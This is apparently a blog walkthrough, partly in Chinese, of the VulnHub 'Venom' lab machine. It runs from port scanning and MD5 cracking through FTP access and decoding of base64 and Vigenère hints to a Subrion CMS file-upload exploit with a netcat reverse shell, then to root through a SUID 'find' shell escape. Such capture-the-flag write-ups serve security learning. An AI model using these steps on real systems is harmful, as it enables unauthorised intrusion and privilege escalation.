---
date: 2025-01-27T10:20:56+08:00
title : 'VulnHub-Vemon'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.1.43 -p 21,80,139,443,445 -o nmapscan/nmap_tcp
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 3.0.3
80/tcp  open  http        Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.29 (Ubuntu)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
443/tcp open  http        Apache httpd 2.4.29
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
MAC Address: 08:00:27:46:27:51 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: Hosts: VENOM, 127.0.1.1; OS: Unix

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
|_clock-skew: mean: -1h49m57s, deviation: 3h10m31s, median: 2s
| smb2-time:
|   date: 2025-01-27T02:22:14
|_  start_date: N/A
|_nbstat: NetBIOS name: VENOM, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.7.6-Ubuntu)
|   Computer name: venom
|   NetBIOS computer name: VENOM\x00
|   Domain name: \x00
|   FQDN: venom
|_  System time: 2025-01-27T07:52:14+05:30
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

$ curl http://192.168.1.43/
...
<!...<5f2a66f947fa5690c26506f66bde5c23> follow this to get access on somewhere.....-->
$ echo '5f2a66f947fa5690c26506f66bde5c23'  > hash; john hash --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5
hostinger        (?)

$ ftp 192.168.1.43
Connected to 192.168.1.43.
220 (vsFTPd 3.0.3)
Name (192.168.1.43:dingtom): hostinger
331 Please specify the password.
Password: hostinger
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

ftp> cd files
250 Directory successfully changed.

ftp> get hint.txt
local: hint.txt remote: hint.txt
229 Entering Extended Passive Mode (|||46411|)
150 Opening BINARY mode data connection for hint.txt (384 bytes).
100% |****************************************************************************************|   384       60.22 KiB/s    00:00 ETA
226 Transfer complete.
384 bytes received in 00:00 (43.69 KiB/s)
ftp> bye
221 Goodbye.

$ cat hint.txt
        Hey there...

T0D0 --

* You need to follow the 'hostinger' on WXpOU2FHSnRVbWhqYlZGblpHMXNibHBYTld4amJWVm5XVEpzZDJGSFZuaz0= also aHR0cHM6Ly9jcnlwdGlpLmNvbS9waXBlcy92aWdlbmVyZS1jaXBoZXI=
* some knowledge of cipher is required to decode the dora password..
* try on venom.box
password -- L7f9l8@J#p%Ue+Q1234 -> deocode this you will get the administrator password

Have fun .. :)
```

嘿。。。

待办事项--

*您需要在WXpOU2FHSnRVbWhqY1ZGblpHMXNibHBYTld4amJWVm5XVEpzZDJGSFZuaz0=也就是aHR0cHM6Ly9jcn1wdG1pLmNvbS9waXB1cy92aWdlbmVyZS1jaXBoZXI=

*需要一些密码知识来解码 dora 的密码。。

*试一下  venom.box

```text
密码--L7f918@J#p%Ue+Q1234->deocode您将获得管理员密码


$ echo 'WXpOU2FHSnRVbWhqYlZGblpHMXNibHBYTld4amJWVm5XVEpzZDJGSFZuaz0=' | base64 -d | base64 -d | base64 -d
standard vigenere cipher
```

标准维格纳密码

```text
$ echo 'aHR0cHM6Ly9jcnlwdGlpLmNvbS9waXBlcy92aWdlbmVyZS1jaXBoZXI=' | base64 -d
https://cryptii.com/pipes/vigenere-cipher
```

打开以后是一个解码网站

使用 hostinger 解一下码

得到 E7r9t8@Q#h%Hy+M1234

```text
$ cat /etc/hosts
...
# tmp
192.168.1.43   venom.box
```

加入一下 hosts

看到主页不同了，看到有个按键是进入 管理员面板

```text
https://github.com/intelliants/subrion/issues/801


$ curl http://venom.box/uploads/1.phar
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.43] 51768
Linux venom 5.4.0-42-generic #46~18.04.1-Ubuntu SMP Fri Jul 10 07:21:24 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 09:50:49 up  2:00,  0 users,  load average: 0.00, 0.00, 0.05
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$

www-data@venom:/var/www/html/subrion/backup$ cat .htaccess
allow from all
You_will_be_happy_now :)
FzN+f2-rRaBgvALzj*Rk#_JJYfg8XfKhxqB82x_a

www-data@venom:/var/www/html/subrion/backup$ grep -E '/bin/(sh|bash|zsh|fish|dash)' /etc/passwd
root:x:0:0:root:/root:/bin/bash
nathan:x:1000:1000:nathan,,,:/home/nathan:/bin/bash
hostinger:x:1002:1002:,,,:/home/hostinger:/bin/bash

www-data@venom:/var/www/html/subrion/backup$ su nathan
Password: FzN+f2-rRaBgvALzj*Rk#_JJYfg8XfKhxqB82x_a

nathan@venom:~$ id
uid=1000(nathan) gid=1000(nathan) groups=1000(nathan),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lpadmin),126(sambashare)
nathan@venom:~$ cat user.txt
W3_@r3_V3n0m:P

nathan@venom:~$ sudo -l
[sudo] password for nathan:
Matching Defaults entries for nathan on venom:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nathan may run the following commands on venom:
    (root) ALL, !/bin/su
    (root) ALL, !/bin/su

nathan@venom:~$ find / -perm -4000 -type f 2>/dev/null
/opt/VBoxGuestAdditions-6.1.20/bin/VBoxDRMClient
/usr/bin/find
/usr/bin/pkexec
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/arping
/usr/bin/gpasswd
/usr/bin/traceroute6.iputils
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/sudo
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
...

nathan@venom:~$ ls -la /usr/bin/find
-rwsr-s--- 1 root nathan 238080 Nov  5  2017 /usr/bin/find
nathan@venom:~$ sudo install -m =xs $(which find) .
nathan@venom:~$ ./find . -exec /bin/sh -p \; -quit
# id
uid=1000(nathan) gid=1000(nathan) euid=0(root) egid=0(root) groups=0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lpadmin),126(sambashare),1000(nathan)
# cd /root
# ls
root.txt  snap

# cat root.txt
#root_flag
H@v3_a_n1c3_l1fe.
```
